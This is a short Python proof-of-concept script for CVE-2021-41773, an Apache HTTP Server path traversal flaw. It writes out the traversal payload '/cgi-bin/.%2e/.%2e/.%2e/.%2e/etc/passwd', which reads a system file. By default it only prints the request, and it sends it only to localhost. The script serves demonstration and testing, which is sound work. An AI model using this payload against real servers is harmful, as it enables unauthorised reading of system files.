
import argparse
import requests
from urllib.parse import urlparse

CVE = "CVE-2021-41773"

# Демонстрационный URL для проверки Path Traversal
VULNERABLE_PATH = "/cgi-bin/.%2e/.%2e/.%2e/.%2e/etc/passwd"


def main():
    parser = argparse.ArgumentParser(
        description=f"PoC demonstration for {CVE}"
    )

    parser.add_argument(
        "--target",
        default="http://127.0.0.1:8080",
        help="Local Apache server address"
    )

    parser.add_argument(
        "--send",
        action="store_true",
        help="Send HTTP request to localhost"
    )

    args = parser.parse_args()

    target = args.target.rstrip("/")
    parsed = urlparse(target)

    print("=" * 50)
    print(f" PoC: {CVE}")
    print(" Apache HTTP Server - Path Traversal")
    print("=" * 50)

    url = target + VULNERABLE_PATH

    print("\n[+] HTTP request generated:")
    print(f"GET {url}")

    if not args.send:
        print("\n[!] POTENTIAL ATTACK DETECTED")
        print("[+] Path Traversal request successfully simulated.")
        print("[*] Simulation mode: request was not sent.")
        return

    if parsed.scheme not in ("http", "https") or parsed.hostname not in (
        "127.0.0.1", "localhost", "::1"
    ):
        print("\n[-] Error: only localhost is allowed.")
        return

    try:
        response = requests.get(url, timeout=5)

        print("\n[*] Server response:")
        print(f"HTTP status: {response.status_code}")

        if response.status_code == 200:
            print("[!] Server returned HTTP 200.")
            print("[!] Potential vulnerability requires further verification.")
        else:
            print("[-] Vulnerability was not confirmed.")

    except requests.RequestException as error:
        print(f"\n[-] Connection error: {error}")


if __name__ == "__main__":
    main()
